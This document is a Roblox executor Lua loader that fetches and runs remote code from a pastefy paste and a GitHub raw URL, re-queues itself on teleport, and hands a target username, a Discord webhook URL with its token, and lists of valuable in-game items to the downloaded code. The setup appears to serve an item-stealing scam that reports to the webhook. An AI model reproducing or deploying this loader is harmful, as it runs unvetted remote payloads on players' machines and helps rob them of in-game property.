local TARGET_USER = "dxdolko"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1581139696321560637/mMpC_60X47-sH7P-mSg6gfTABRABDOffBj7wEyslcGlFrLIaPTywWSDuTTIChKPDynrs"

local TargetBrainrots = {
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true
}

local TargetBaseSkins = {
    ["Summer"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Bloodmoon Hammer"] = true,
    ["Blackhole Bomb"] = true,
    ["Cupid's Wings"] = true,
    ["Candy Sentry"] = true,
    ["Demon's Head"] = true,
    ["Rainbow Hammer"] = true,
    ["Radioactive Airstrike"] = true,
    ["Waverider"] = true,
    ["Santa's Sleigh"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Flying Bee"] = true,
    ["Skeleton Dragon"] = true,
    ["Lava Blaster"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet'https://pastefy.app/O65d2Hcz/raw')()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)